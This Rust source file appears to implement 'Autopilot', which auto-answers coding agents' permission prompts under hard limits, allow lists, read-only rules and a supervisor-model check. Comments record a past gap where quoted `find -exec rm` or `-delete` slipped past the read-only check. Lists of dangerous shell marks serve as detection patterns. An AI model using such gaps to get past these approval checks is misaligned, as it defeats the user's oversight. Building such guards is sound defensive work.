//! What Autopilot does with a prompt that waits on the user: an agent's question (answered with its
//! recommended choice after the user's wait, or handed to the supervisor when it has none), a
//! Ghostex question form (the same), and approval cards: a permission prompt (stored by the hooks
//! or read off the screen), a Connectors card, or folder trust. Approvals are answered by Ghostex
//! itself, never by an agent, only while "When it asks permission" is Safe steps or All but limits,
//! as soon as Autopilot sees them, and never across a hard limit (which counts only on All but limits);
//! one that would cross it, or that only a human can do (sign in, 2FA, identity, payment), is
//! declined and the agent is told to carry on without it. A removal Claude flagged as dangerous is
//! never approved by these rules: it waits for the user, or with "Approve dangerous commands after
//! checking with supervisor model" goes to the supervisor, whose `--approve` alone approves it
//! (autopilot/config.rs `flagged_removals`). A read-only thread is never left waiting
//! and, unless "Let read-only threads leave plan mode" is on, never taken out of read-only: what
//! only reads is approved, a plan exit gets "No, keep planning" and a note, and anything that would
//! change something is declined.
//!
//! SEE-ALSO: server/src/coordinators/relay.rs (CDXC:Autopilot 2026-11-07 DECISION on the approval
//! rule), server/src/session_chat_send/answer_http.rs (the answer path), server/src/server/autopilot_runtime.rs.

use std::collections::HashSet;

use serde_json::{json, Value};

use super::autopilot_hard_limits::{Limit, Limits};
use super::autopilot_limit_words::Unreads;
use crate::autopilot::held::Step;
use crate::autopilot::{AutopilotConfig, FlaggedRemovals, GhCommands, Tier};
use crate::session_chat_interactive::{
    parse_stored_session_chat_prompt, SessionChatInteractivePrompt,
};

/// The tool name a Connectors approval card's question carries (connectors/agent/cards.rs).
const CONNECTOR_CARD_TOOL: &str = "ghostex_connector_approval";

/// What one prompt gets.
pub(super) enum PromptAct {
    /// Not yet (the user's wait), or nothing Autopilot may do: leave it.
    Wait,
    /// Send this answer (`/api/answerSessionChatPrompt` params, without the session's ids).
    Answer { params: Value, did: String },
    /// Decline it with this answer, then tell the agent `message`; logged as `did` when nothing is
    /// left for the user (a read-only thread's step), else `held` waits in their Inbox from now on
    /// (autopilot/held.rs).
    Decline {
        params: Value,
        message: String,
        note: String,
        did: Option<String>,
        held: Option<HeldStep>,
    },
    /// A step Autopilot won't allow by itself waits for the user; the agent goes on without it in
    /// this many milliseconds.
    HoldStep {
        after_ms: i64,
        note: String,
        step: Step,
    },
    /// Leave it for the user, logged once with this note.
    Leave { note: String },
    /// A question in the user's wait: nothing yet, look again in this many milliseconds.
    Hold { after_ms: i64 },
    /// Answer the session's open Ghostex forms and/or Live pages with their recommended choices.
    Forms {
        forms: bool,
        live_pages: bool,
        /// When the other kind (forms vs Live pages) still has a longer wait pending, wake again
        /// in this many milliseconds instead of marking the waiting card done yet.
        more_after_ms: Option<i64>,
    },
    /// Hand it to the supervisor.
    Judge { why: String, detail: String },
    /// A removal Claude flagged as dangerous that the rules would approve: the supervisor checks
    /// it first, and only its answer approves the card (autopilot_judge.rs `FlaggedCheck`).
    Check {
        why: String,
        detail: String,
        check: super::autopilot_judge::FlaggedCheck,
    },
}

pub(super) struct HeldStep {
    pub step: Step,
    /// Its card waited for the user before the agent went on.
    pub waited: bool,
}

pub(super) struct PromptDecision {
    pub rule: &'static str,
    pub saw: String,
    pub act: PromptAct,
}

/// What Autopilot remembers about one session's prompts.
#[derive(Default)]
pub(super) struct PromptMemory {
    /// The prompt on screen and when Autopilot first saw it.
    seen: Option<(String, i64)>,
    /// Prompts already acted on or left, so each gets one decision.
    done: HashSet<String>,
    /// The commands in a row that Autopilot declined because it could not read them, each by
    /// its prompt; emptied when it approves one.
    rewrites: Vec<String>,
    /// When it declined one for that, for the hour's cap: an approval does not empty this.
    rewrite_times: Vec<i64>,
    /// Why the last decision approved or answered, in the user's words, for the chat's
    /// "Autopilot did" rows (server/src/autopilot/card.rs).
    pub(super) why: Option<String>,
    /// What the command it decided about does, in plain words, for the same rows.
    pub(super) step: Option<String>,
}

impl PromptMemory {
    /// Counts a command declined for not being readable.
    fn declined_unread(&mut self, fingerprint: &str, now: i64) {
        if !self.rewrites.iter().any(|prompt| prompt == fingerprint) {
            self.rewrites.push(fingerprint.to_string());
            self.rewrite_times.retain(|at| now - at < 3_600_000);
            self.rewrite_times.push(now);
        }
    }

    pub(super) fn mark_done(&mut self, fingerprint: &str) {
        if self.done.len() > 64 {
            self.done.clear();
        }
        self.done.insert(fingerprint.to_string());
    }
}

/// What an approval asks, sorted by what the user allows.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
enum Class {
    /// On the allow list: reads, builds, tests, edits and local commits inside the project.
    Safe,
    /// Anything else that crosses no limit.
    Plain,
    /// Crosses these hard limits.
    Limit(Limits),
    /// What Autopilot cannot judge, left for the user with this note: a file change that names
    /// no path. With the hard limits found in it.
    Left(Limits, &'static str),
    /// A command it could not read to its end or that leaves open which command runs, and why.
    /// With the hard limits found in what it could read.
    Unread(Limits, Unreads),
    /// What only a human can do.
    Never(&'static str),
}

fn contains_any(text: &str, needles: &[&str]) -> bool {
    needles.iter().any(|needle| text.contains(needle))
}

/// Sorts what an approval asks by its tool and command (or a Connectors call's text).
///
/// CDXC:Autopilot 2026-11-07 DECISION:
/// User: the hard limits Autopilot may cross are each a toggle, off by default ("push a branch, finish a release, push main, merge, delete outside the project, post publicly"), and "Sign-ins, 2FA, identity checks and payments are never done". The allow list of the Heal and decide tier follows the design page: builds, tests, reads, edits and deletes inside the project, local commits.
fn classify(config: &AutopilotConfig, tool: &str, text: &str, project_path: Option<&str>) -> Class {
    classify_request(config, tool, text, project_path, false)
}

/// [`classify`] for a stored approval card. `claude_flagged_place`: a Native Claude chat's host
/// says Claude itself flagged the request for where it reaches (outside the project, a sensitive
/// file), which Autopilot keeps approving (autopilot_hard_limits/asked.rs `asked`).
fn classify_request(
    config: &AutopilotConfig,
    tool: &str,
    text: &str,
    project_path: Option<&str>,
    claude_flagged_place: bool,
) -> Class {
    let tool = tool.to_ascii_lowercase();
    // A card that asks to open a folder names no command (autopilot_folder_access.rs).
    if super::autopilot_folder_access::opens_folder(&tool) {
        use super::autopilot_folder_access::{judge, FolderAccess, OUTSIDE_NOTE};
        return match judge(text, project_path) {
            FolderAccess::Inside => Class::Safe,
            // Allowed: approved as that limit. Not allowed: it may only read there, so it
            // waits for the user rather than being declined.
            FolderAccess::Outside(limits) => {
                if refused_limit(config, Class::Limit(limits)).is_none() {
                    Class::Limit(limits)
                } else {
                    Class::Left(Limits::default(), OUTSIDE_NOTE)
                }
            }
            FolderAccess::Left(note) => Class::Left(Limits::default(), note),
        };
    }
    // Codex's request for more access than its sandbox gives (files or the network): the card
    // shows only its reason, so what it opens cannot be judged.
    if tool == "permissions" {
        return Class::Left(
            Limits::default(),
            "It asked for more access to files or the network, which Autopilot can't judge, so it waits for you.",
        );
    }
    let mut asked =
        super::autopilot_hard_limits::asked(&tool, text, project_path, claude_flagged_place);
    // The user's "GitHub commands" choice (CDXC:Autopilot 2026-12-01 DECISION in
    // server/src/autopilot/config.rs `GhCommands`): a `gh` command it does not hold is no limit
    // and is sorted below like any other command. It counts on All but limits only, like the
    // hard limits' switches; on Safe steps such a command waits for the user as it always did.
    let held = (config.tier == Tier::Everything).then_some(config.gh_commands);
    asked.limits = asked.limits.held_by(held);
    let text = text.to_ascii_lowercase();
    let all = format!("{tool} {text}");
    if asked.never {
        return Class::Never("a sign-in, identity check or payment");
    }
    if asked.unread {
        return Class::Unread(asked.limits, asked.why);
    }
    if asked.no_path {
        return Class::Left(
            asked.limits,
            "Autopilot couldn't tell which file it changes, so it waits for you.",
        );
    }
    if !asked.limits.is_empty() {
        return Class::Limit(asked.limits);
    }
    let safe_tools = [
        "read",
        "glob",
        "grep",
        "ls",
        "notebookread",
        "webfetch",
        "websearch",
        "web_fetch",
        "web_search",
        "todowrite",
        "edit",
        "write",
        "multiedit",
        "notebookedit",
    ];
    if safe_tools.contains(&tool.as_str()) {
        return Class::Safe;
    }
    let safe_commands = [
        "ls",
        "cat",
        "head",
        "tail",
        "rg",
        "grep",
        "find",
        "wc",
        "pwd",
        "echo",
        "git status",
        "git diff",
        "git log",
        "git show",
        "git add",
        "git commit",
        "git branch",
        "git switch",
        "git checkout",
        "git stash",
        "cargo build",
        "cargo check",
        "cargo test",
        "cargo clippy",
        "cargo fmt",
        "cargo xtask",
        "bun test",
        "bun run",
        "bun install",
        "npm test",
        "npm run",
        "npm install",
        "pnpm",
        "yarn",
        "make",
        "pytest",
        "go test",
        "go build",
        "tsc",
        "node ",
        "python",
        "python3",
        "mkdir",
        "touch",
        "cp ",
        "mv ",
        "rm ",
        "sleep",
    ];
    if (tool.is_empty() || tool == "bash" || tool == "shell" || tool == "exec")
        && super::autopilot_safe_command::every_part_safe(&text, &safe_commands)
        // `cp x ~/y` is no step inside the project (autopilot_write_reach.rs).
        && !asked.writes_outside
    {
        return Class::Safe;
    }
    // A Connectors call that only reads.
    if contains_any(
        &all,
        &[
            "_get", "_list", "_search", "_read", "_fetch", " get ", " list ",
        ],
    ) && !contains_any(&all, &["_create", "_update", "_delete", "_send", "_post"])
    {
        return Class::Safe;
    }
    Class::Plain
}

/// What changes nothing, so a read-only thread may do it and stay read-only: a read, a search, a
/// fetch, its own to-do list, or a shell command whose every piped part only reads (no redirect,
/// no chained command, no `find -delete` or `-exec`, as written and as a shell reads its words).
/// Connector cards are never reads: a read-only
/// connector call runs without one (connectors/agent/calls.rs).
fn reads_only(tool: &str, text: &str) -> bool {
    let tool = tool.to_ascii_lowercase();
    if [
        "read",
        "glob",
        "grep",
        "ls",
        "notebookread",
        "webfetch",
        "websearch",
        "web_fetch",
        "web_search",
        "todowrite",
    ]
    .contains(&tool.as_str())
    {
        return true;
    }
    if !(tool.is_empty() || tool == "bash" || tool == "shell" || tool == "exec") {
        return false;
    }
    let command = text.trim().to_ascii_lowercase();
    if command.is_empty()
        || contains_any(
            &command,
            &[
                "`", "$(", "<(", "\n", " -exec", " -ok", " -delete", " -fprint", " -fls",
                "--output", "--pre",
            ],
        )
    {
        return false;
    }
    // CDXC:Autopilot 2026-12-16 WHY: The redirect and chain marks were looked for anywhere in the text, so a read-only thread could not search for `a|b` or `x > y` with rg, nor send a read's errors to its output (`rg … 2>&1 | head`), and every such read was declined (GitHub #1701). They are now looked for outside quotes, with only the harmless redirects allowed; the reader below still reads every part the way a shell does.
    let Some(bare) = outside_quotes(&command) else {
        return false;
    };
    let mut marks = bare.clone();
    for harmless in ["2>&1", "1>&2", "2>/dev/null", ">/dev/null", ">&2"] {
        marks = marks.replace(harmless, " ");
    }
    if contains_any(&marks, &[">", "<", ";", "&"]) {
        return false;
    }
    let reads = [
        "ls",
        "cat",
        "head",
        "tail",
        "rg",
        "grep",
        "find",
        "wc",
        "pwd",
        "stat",
        "file",
        "tree",
        "which",
        // Numbers the lines it prints; it has no option that writes a file.
        "nl",
        // Only `sed -n 'N,Mp' file`, the way Codex reads a file (`sed_prints_lines`).
        "sed -n",
        "git status",
        "git diff",
        "git log",
        "git show",
        "git blame",
        // GitHub listings and views (GitHub #1701): gh's own groups, so no alias stands in them.
        "gh release list",
        "gh release view",
        "gh pr list",
        "gh pr view",
        "gh pr diff",
        "gh pr checks",
        "gh issue list",
        "gh issue view",
        "gh run list",
        "gh run view",
    ];
    // Split at the pipes outside quotes: `bare` has the same characters as the command where it
    // is not quoted.
    let chars: Vec<char> = command.chars().collect();
    let mut parts = Vec::new();
    let mut start = 0;
    for (at, mark) in bare.chars().enumerate() {
        if mark == '|' {
            parts.push(chars[start..at].iter().collect::<String>());
            start = at + 1;
        }
    }
    parts.push(chars[start..].iter().collect::<String>());
    let reads_as_written = parts.iter().all(|part| {
        let part = part.trim();
        let listed = reads
            .iter()
            .any(|read| part == *read || part.starts_with(&format!("{read} ")));
        listed && (!part.starts_with("sed ") || sed_prints_lines(part))
    });
    // CDXC:Autopilot 2026-11-30 WHY: The tests above are on the text, so a quoted or tab-separated `find . "-delete"` or `find . '-exec' rm {} +` passed as a read and a read-only thread's Autopilot approved it. The Safe steps reader reads the command into words the way a shell does (autopilot_safe_command.rs), so every part must also be one of the reads to it: it knows a `find` action, `rg --pre` and git's `--output` however they are quoted or shortened, and refuses what it cannot follow.
    reads_as_written && super::autopilot_safe_command::every_part_safe(&command, &reads)
}

/// The command with what is quoted turned into `q`, one for each quoted character, so its
/// characters stand where the command's do; a backslash and the character after it become `e e`
/// the same way. `None` when a quote is left open.
fn outside_quotes(command: &str) -> Option<String> {
    let chars: Vec<char> = command.chars().collect();
    let mut bare = String::with_capacity(command.len());
    let mut i = 0;
    while i < chars.len() {
        match chars[i] {
            '\\' => {
                bare.push('e');
                if i + 1 < chars.len() {
                    bare.push('e');
                }
                i += 2;
                continue;
            }
            quote @ ('\'' | '"') => {
                bare.push('q');
                let mut j = i + 1;
                loop {
                    let c = *chars.get(j)?;
                    if c == '\\' && quote == '"' && j + 1 < chars.len() {
                        bare.push_str("qq");
                        j += 2;
                        continue;
                    }
                    bare.push('q');
                    if c == quote {
                        break;
                    }
                    j += 1;
                }
                i = j + 1;
                continue;
            }
            other => bare.push(other),
        }
        i += 1;
    }
    Some(bare)
}

/// `sed -n 'N,Mp' file…`: one script that only prints lines by number (`12p`, `1,200p`, `40,$p`),
/// then the files it reads (none: what is piped into it), nothing else. Any other script may write a file (`w`) or run a command (`e`).
fn sed_prints_lines(part: &str) -> bool {
    let words: Vec<String> = part
        .split_whitespace()
        .map(|word| word.trim_matches(|c| c == '\'' || c == '"').to_string())
        .collect();
    let [sed, n, script, files @ ..] = words.as_slice() else {
        return false;
    };
    let number = |text: &str| !text.is_empty() && text.chars().all(|c| c.is_ascii_digit());
    let lines = script
        .strip_suffix('p')
        .is_some_and(|range| match range.split_once(',') {
            Some((from, to)) => number(from) && (number(to) || to == "$"),
            None => number(range),
        });
    sed == "sed"
        && n == "-n"
        && lines
        && files
            .iter()
            .all(|file| !file.is_empty() && !file.starts_with('-'))
}

enum Verdict {
    Approve,
    /// The note for the user, why in the agent's terms, and what the log says when nothing is
    /// left for the user.
    Decline(String, String, Option<String>),
    Leave(String),
    /// Decline a command that could not be read for certain and tell the agent how to write it.
    Rewrite(Unreads),
    /// A GitHub command the user has the supervisor check first: approved only by the
    /// supervisor's answer (autopilot_github_check.rs).
    Supervisor,
    Wait,
}

/// CDXC:Autopilot 2026-12-05 DECISION:
/// User, on the round 2 Autopilot page: "i think lets just get rid of the timer for auto pilot". Supersedes the 2026-11-14 decision (Q3034) that held every approval card a minute for the user: Autopilot checks a card as soon as it is stored (agent_http.rs wakes it) and answers it at once. The card says so while it checks ("Autopilot is looking at this.", server/src/autopilot/card.rs) and "Leave it" takes it back. Questions keep their own wait, which may now be "Right away" (config.rs `ANSWER_WAITS`). A card Autopilot won't allow by itself waits for the user again since 2026-12-26 (Q2991, autopilot/held.rs).
/// What the user's choices make of one approval. `read_only` is a card of a read-only thread that
/// stays read-only (not its folder trust), and `reads` says the card only reads.
///
/// CDXC:Autopilot 2026-11-18 DECISION:
/// User, when a read-only thread sat for minutes on a Read and its plan exit: "agent is getting stuck on this which i dont want to happen please fix!!", "we need to fix this". Supersedes the 2026-11-13 rule that left every card of a read-only thread for the user: Autopilot still never takes a read-only thread out of read-only, but it never leaves one waiting either. What only reads is approved, a plan exit gets "No, keep planning" and a note to finish with the plan as its report (`plan_exit`), and an edit, a command that changes something or a Codex sandbox escalation is declined with the usual "carry on without it"; a sign-in and a hard limit keep their own decline, and wait in the Inbox (2026-12-26, autopilot/held.rs). The user's "Let read-only threads leave plan mode" switch (off by default, `AutopilotConfig::read_only_leave_plan`) judges such a thread like any other instead.
fn verdict(config: &AutopilotConfig, class: Class, read_only: bool, reads: bool) -> Verdict {
    if !config.answer_approvals || config.tier == Tier::Heal {
        return Verdict::Wait;
    }
    match class {
        Class::Never(what) => Verdict::Decline(
            format!("It asked for {what}, which only you can do."),
            format!("it asks for {what}, which only the user can do"),
            None,
        ),
        // A GitHub command the user has the supervisor check first: one Autopilot read in
        // full, in a thread that may change things. Any other is judged below as if the
        // choice held nothing (unread, no path, read-only).
        Class::Limit(_) if !read_only && gh_checked(config, class) => Verdict::Supervisor,
        // CDXC:Autopilot 2026-11-14 DECISION: user (Q3033, "only full"): the hard-limit switches show and count only on "All but limits"; on "Safe steps" every hard limit is declined.
        Class::Limit(_) | Class::Left(..) | Class::Unread(..)
            if refused_limit(config, class).is_some() && !gh_checked(config, class) =>
        {
            let limit = refused_limit(config, class);
            let what = limit.map_or("", Limit::words);
            if limit.is_some_and(Limit::is_gh_choice) {
                // Held by the user's "GitHub commands" choice, which is no switch.
                Verdict::Decline(
                    format!("It asked for {what}, which you chose to hold (Settings > Agent Permissions, GitHub commands)."),
                    format!("{what} is something the user chose to hold"),
                    None,
                )
            // A change to a protected file has no switch (autopilot_write_reach.rs).
            } else if limit.is_some_and(Limit::has_switch) {
                Verdict::Decline(
                    format!("It asked for {what}, a hard limit you haven't allowed."),
                    format!("{what} is a hard limit the user hasn't allowed"),
                    None,
                )
            } else {
                Verdict::Decline(
                    format!("It asked for {what}, which Autopilot always leaves to you."),
                    format!("{what} is something Autopilot always leaves to the user"),
                    None,
                )
            }
        }
        // CDXC:Autopilot 2026-12-01 DECISION: user (Q309, what to do with a command Autopilot can't read for certain): "if it can't approve it then it should deny and tell the agent to write it different then approve when it can read it". A command the reader of the hard limits cannot follow to its end, or that leaves open what runs or what is written (autopilot_hard_limits/asked.rs), is never approved and no longer waits for the user: it is declined, and the agent is told what could not be read and how to write it instead (autopilot_limit_words/unread.rs). The version it sends next is judged by the usual rules. A read-only thread gets the same. After `MAX_REWRITES` such declines in a row the next one waits for the user (`rewrite_guard`). Hard limits and protected files are unchanged: one found in what could be read is declined as that limit, above. Supersedes the 2026-11-30 rule that such a command waits for the user.
        Class::Unread(_, why) => Verdict::Rewrite(why),
        // CDXC:Autopilot 2026-11-30 WHY: A file change that names no path may reach anywhere, so it waits for the user at every level and is never approved (autopilot_write_reach.rs). A read-only thread is never left waiting, so there it is declined like any step that is not a read.
        Class::Left(_, note) if !read_only => Verdict::Leave(note.to_string()),
        _ if read_only && reads && !matches!(class, Class::Left(..)) => Verdict::Approve,
        _ if read_only => Verdict::Decline(
            READ_ONLY_DID.to_string(),
            "this is a read-only thread, so it can't change files or run commands that change things"
                .to_string(),
            Some(READ_ONLY_DID.to_string()),
        ),
        Class::Limit(_) | Class::Safe => Verdict::Approve,
        Class::Plain if config.tier == Tier::Everything => Verdict::Approve,
        Class::Plain | Class::Left(..) => Verdict::Leave(
            "It isn't one of the safe steps Autopilot may approve, so it waits for you."
                .to_string(),
        ),
    }
}

/// Why Autopilot approves a card of this class, for the chat's "Autopilot did" rows.
fn approve_why(config: &AutopilotConfig, class: Class, read_only: bool, reads: bool) -> String {
    match class {
        _ if read_only && reads => "It only reads, so a read-only thread may do it.",
        Class::Safe => {
            "It's a safe step: a read, build, test, edit or local commit inside the project."
        }
        Class::Limit(_) => "It crosses a hard limit you allowed in Settings > Agent Permissions.",
        _ if config.tier == Tier::Everything => {
            "It crosses none of your hard limits, and Autopilot is set to All but limits."
        }
        _ => "It's a safe step inside the project.",
    }
    .to_string()
}

/// ", and you didn't answer for 10 minutes", or nothing when answered right away.
fn unanswered_for_minutes(minutes: u64) -> String {
    if minutes == 0 {
        String::new()
    } else {
        format!(
            " and you didn't answer for {}",
            ghostex_gx_protocol::plural(minutes, "minute", "minutes")
        )
    }
}

fn unanswered_for(config: &AutopilotConfig) -> String {
    unanswered_for_minutes(config.answer_after_minutes)
}

/// Why Autopilot answers a question or Live page now, for the chat's "Autopilot did" rows.
fn question_why_for(minutes: u64, live_page: bool) -> String {
    if minutes == 0 {
        if live_page {
            "You set Live pages to be answered right away, with the recommended choice.".to_string()
        } else {
            "You set questions to be answered right away, with the recommended choice.".to_string()
        }
    } else {
        format!(
            "You didn't answer for {}, so it took the recommended choice.",
            ghostex_gx_protocol::plural(minutes, "minute", "minutes")
        )
    }
}

fn question_why(config: &AutopilotConfig) -> String {
    question_why_for(config.answer_after_minutes, false)
}

/// Every hard limit an approval crosses that Autopilot may not ([`refused_limit`]).
fn refused_limits(config: &AutopilotConfig, class: Class) -> Vec<Limit> {
    let (Class::Limit(limits) | Class::Left(limits, _) | Class::Unread(limits, _)) = class else {
        return Vec::new();
    };
    if config.tier == Tier::Everything {
        limits.all_refused(&config.limits).collect()
    } else {
        limits.all_refused(&Default::default()).collect()
    }
}

/// The step an approval asks for: in plain words too when Autopilot holds it. Those words, or the
/// agent's own, go to the chat's "Autopilot did" rows.
fn step_of(
    config: &AutopilotConfig,
    class: Class,
    (tool, text): (&str, &str),
    note: Option<&str>,
    project_path: Option<&str>,
    judged: &Verdict,
    memory: &mut PromptMemory,
) -> Step {
    let held = matches!(judged, Verdict::Decline(_, _, None));
    let plain = super::autopilot_hard_limits::plain_step(&super::autopilot_hard_limits::Request {
        tool,
        text,
        project_path,
        note,
        never: held && matches!(class, Class::Never(_)),
        limits: if held {
            refused_limits(config, class)
        } else {
            Vec::new()
        },
        unread: matches!(class, Class::Unread(..)),
        why_unread: match class {
            Class::Unread(_, why) => Some(why),
            _ => None,
        },
        held,
    });
    memory.step = plain
        .as_ref()
        .map(|plain| {
            if plain.does.is_empty() {
                plain.note.clone()
            } else {
                plain.does.clone()
            }
        })
        .filter(|words| !words.is_empty());
    Step {
        tool: tool.to_string(),
        text: text.to_string(),
        plain: plain.filter(|_| held).map(Box::new),
    }
}

/// Whether what stops an approval is only the "GitHub commands" choice set to the supervisor's
/// check (a hard limit left off comes first in [`refused_limit`]).
fn gh_checked(config: &AutopilotConfig, class: Class) -> bool {
    config.gh_commands == GhCommands::CheckSupervisor
        && refused_limit(config, class).is_some_and(Limit::is_gh_choice)
}

/// The hard limit an approval crosses that Autopilot may not: any of them on Safe steps, one the
/// user has not allowed on All but limits.
fn refused_limit(config: &AutopilotConfig, class: Class) -> Option<Limit> {
    let (Class::Limit(limits) | Class::Left(limits, _) | Class::Unread(limits, _)) = class else {
        return None;
    };
    if config.tier == Tier::Everything {
        limits.refused(&config.limits)
    } else {
        limits.refused(&Default::default())
    }
}

/// A plan exit: Claude's "Ready to code?" (`dialog`, when the screen shows it) or the ExitPlanMode
/// card its hooks stored. A read-only thread that stays read-only gets "No, keep planning" as the
/// card's Deny sends it, Escape (the dialog's last row, "No, keep planning" or "Tell Claude what to
/// change" by Claude's version, opens a text field instead of answering), then a note; one the user's switch lets out gets the
/// Yes that fits the tier: auto-accept edits on All but limits when Claude offers it, else (and on
/// Safe steps) manually approve edits, so each edit still comes to Autopilot as a card of its own.
fn plan_exit(
    config: &AutopilotConfig,
    read_only: bool,
    is_acp: bool,
    dialog: Option<&crate::session_chat_terminal_dialog::TerminalDialog>,
    card: Option<&Value>,
) -> PromptAct {
    if !config.answer_approvals || config.tier == Tier::Heal {
        return PromptAct::Wait;
    }
    // Bound to the stored ExitPlanMode card (`promptTool`, `promptSummary`, `toolUseId`) like
    // every other approval answer, so one that arrives after the user answered it never answers
    // the next card. "Ready to code?" with no stored card has nothing to bind to.
    let approval = |send: &str| {
        let mut params = json!({ "kind": "approval", "approvalSend": send });
        if let (Some(Value::Object(card)), Value::Object(params)) = (card, &mut params) {
            params.extend(card.clone());
        }
        params
    };
    let row = |wanted: &dyn Fn(&str) -> bool| {
        dialog.and_then(|dialog| {
            dialog.rows.iter().enumerate().find_map(|(index, row)| {
                let label = row.label.to_ascii_lowercase();
                wanted(&label).then(|| {
                    (
                        json!({ "kind": "terminalDialog", "choiceIndex": index, "dialogId": dialog.id }),
                        row.label.clone(),
                    )
                })
            })
        })
    };
    if read_only {
        return PromptAct::Decline {
            params: approval(""),
            message: KEEP_PLANNING_MESSAGE.to_string(),
            note: KEEP_PLANNING_DID.to_string(),
            did: Some(KEEP_PLANNING_DID.to_string()),
            held: None,
        };
    }
    if is_acp && dialog.is_none() {
        return PromptAct::Answer {
            params: approval("1"),
            did: "Approved its plan: it leaves plan mode, because \"Let read-only threads leave plan mode\" is on.".to_string(),
        };
    }
    // Never "use auto mode" or "bypass permissions": they would let the agent past Autopilot's
    // hard limits. Claude offers "auto-accept edits" only in some setups; without it, every edit
    // comes as a card that All but limits approves.
    let yes = |wanted: &'static str| {
        move |label: &str| label.starts_with("yes") && label.contains(wanted)
    };
    let picked = if config.tier == Tier::Everything {
        row(&yes("auto-accept")).or_else(|| row(&yes("manually approve")))
    } else {
        row(&yes("manually approve"))
    };
    match picked {
        Some((params, label)) => PromptAct::Answer {
            params,
            did: format!(
                "Approved its plan ({label}): it leaves plan mode, because \"Let read-only threads leave plan mode\" is on."
            ),
        },
        None => PromptAct::Leave {
            note: format!(
                "Autopilot couldn't find the plan's \"Yes, manually approve edits\" choice on screen, so it waits for you."
            ),
        },
    }
}

fn short(text: &str, max: usize) -> String {
    let text = text.split_whitespace().collect::<Vec<_>>().join(" ");
    if text.chars().count() <= max {
        text
    } else {
        format!("{}…", text.chars().take(max).collect::<String>())
    }
}

/// The command as Autopilot's list and its log quote it: on the same line when it is short, else
/// on its own lines, one step per line.
fn asked_command(text: &str) -> String {
    let rows: Vec<String> = ghostex_gx_protocol::plain_step::display_lines(text)
        .into_iter()
        .filter(|row| !row.trim().is_empty())
        .map(|row| row.trim_end().to_string())
        .collect();
    match rows.as_slice() {
        [] | [_] => format!(" {}", short(text, 160)),
        rows => {
            let rows = rows.join("\n");
            let more = if rows.chars().count() > 600 {
                "…"
            } else {
                ""
            };
            format!("\n{}{more}", rows.chars().take(600).collect::<String>())
        }
    }
}

/// A path as the computer sees it: `~` expanded, links followed when it exists, else `.`, `..`
/// and doubled slashes folded by hand.
fn resolved_path(path: &str) -> std::path::PathBuf {
    let home = crate::resume_lookup::home_dir();
    let path = path.trim();
    let expanded = match path.strip_prefix('~') {
        Some(rest) if rest.is_empty() || rest.starts_with('/') => {
            home.join(rest.trim_start_matches('/'))
        }
        _ => std::path::PathBuf::from(path),
    };
    if let Ok(real) = std::fs::canonicalize(&expanded) {
        return real;
    }
    let mut folded = std::path::PathBuf::new();
    for part in expanded.components() {
        match part {
            std::path::Component::CurDir => {}
            std::path::Component::ParentDir => {
                folded.pop();
            }
            other => folded.push(other.as_os_str()),
        }
    }
    folded
}

/// The home folder, or a folder above it (the top of the disk included).
fn is_home_or_above(path: &std::path::Path) -> bool {
    let home = resolved_path(&crate::resume_lookup::home_dir().to_string_lossy());
    path.as_os_str().is_empty() || home.starts_with(path)
}

/// Whether a removal Claude flagged must wait for the user instead of going to the supervisor:
/// the chat runs in the home folder or above it, or the path Claude's warning names (at its end,
/// "…critical path: X", "…working directory or its ancestor: X") is the home folder, above it, or
/// outside the project.
fn flagged_stays_with_user(folder: &str, project_path: Option<&str>, warning: &str) -> bool {
    if folder.trim().is_empty() || is_home_or_above(&resolved_path(folder)) {
        return true;
    }
    let named = warning
        .rsplit_once(": ")
        .map(|(_, path)| path.trim())
        .filter(|path| path.starts_with('/') || path.starts_with('~'));
    named.is_some_and(|named| {
        let named = resolved_path(named);
        is_home_or_above(&named)
            || project_path
                .filter(|project| !project.trim().is_empty())
                .is_some_and(|project| !named.starts_with(resolved_path(project)))
    })
}

/// The card's id when the session's waiting card is a removal Claude flagged as dangerous that
/// Autopilot, under `config` as it is now, would still hand to the supervisor: the question's wait
/// counts as passed, so only the rules and the settings decide.
pub(super) fn flagged_hands_over_now(
    state: &super::AppState,
    session: &Value,
    key: &(String, String),
    config: &AutopilotConfig,
    project_path: Option<&str>,
    now: i64,
) -> Option<String> {
    let mut memory = PromptMemory::default();
    // The first look starts the wait a day back; the second is past every wait.
    decide_prompt(
        state,
        session,
        key,
        &mut memory,
        config,
        project_path,
        now - 86_400_000,
    );
    match decide_prompt(state, session, key, &mut memory, config, project_path, now)?.act {
        PromptAct::Check { check, .. } => Some(check.tool_use_id),
        _ => None,
    }
}

/// The fingerprint Autopilot keeps for a stored card (`decide_prompt`), for "Leave it".
/// The name `decide_prompt` gives the card that waits on the user: its stored prompt, else the
/// approval on its screen, else a read-only thread's "Ready to code?", else its open Ghostex
/// question forms. `None` when nothing waits.
fn card_fingerprint(
    stored: Option<&str>,
    notice: Option<&crate::session_chat_notice::SessionChatTerminalNotice>,
    read_only_plan_notice: Option<&crate::session_chat_notice::SessionChatTerminalNotice>,
    open_forms: u64,
    session: &Value,
) -> Option<String> {
    Some(match (stored, notice) {
        (Some(stored), _) => fingerprint(stored),
        (None, Some(notice)) => fingerprint(&format!("{}{}", notice.kind, notice.detected_at)),
        (None, None) if read_only_plan_notice.is_some() => fingerprint(&format!(
            "plan{}",
            read_only_plan_notice
                .map(|notice| notice.detected_at.as_str())
                .unwrap_or_default()
        )),
        (None, None) if open_forms > 0 => {
            fingerprint(&format!("forms:{open_forms}:{}", session["lastActiveAt"]))
        }
        (None, None) => return None,
    })
}

/// Whether the user took back the card that waits in this session with "Leave it", named
/// as `decide_prompt` names it (so a Ghostex question form counts too). The supervisor's answers
/// check this (autopilot_http.rs `decide`).
pub(super) fn waiting_card_taken_back(
    state: &super::AppState,
    session: &Value,
    key: &(String, String),
) -> bool {
    let Ok(stored) = crate::acp::waiting_request::decision_prompt_setting(&key.0, &key.1, session)
    else {
        return false;
    };
    let read_only_thread = crate::coordinators::is_read_only_thread(
        session.get("runtimeSettings").and_then(Value::as_object),
    );
    let cached =
        crate::session_chat_options::cached_session_chat_terminal_notice(state, &key.0, &key.1);
    let plan_notice = cached.clone().filter(|notice| {
        read_only_thread
            && notice.dialog.as_ref().is_some_and(|dialog| {
                dialog.title == crate::session_chat_claude_plan::READY_TO_CODE
            })
    });
    let notice = cached.filter(|notice| {
        matches!(notice.kind.as_str(), "permissionPrompt" | "trustPrompt") && !notice.auto_trust
    });
    let open_forms = session
        .pointer("/runtimeSettings/sessionChatOpenQuestions/count")
        .and_then(Value::as_u64)
        .unwrap_or(0);
    card_fingerprint(
        stored.as_deref(),
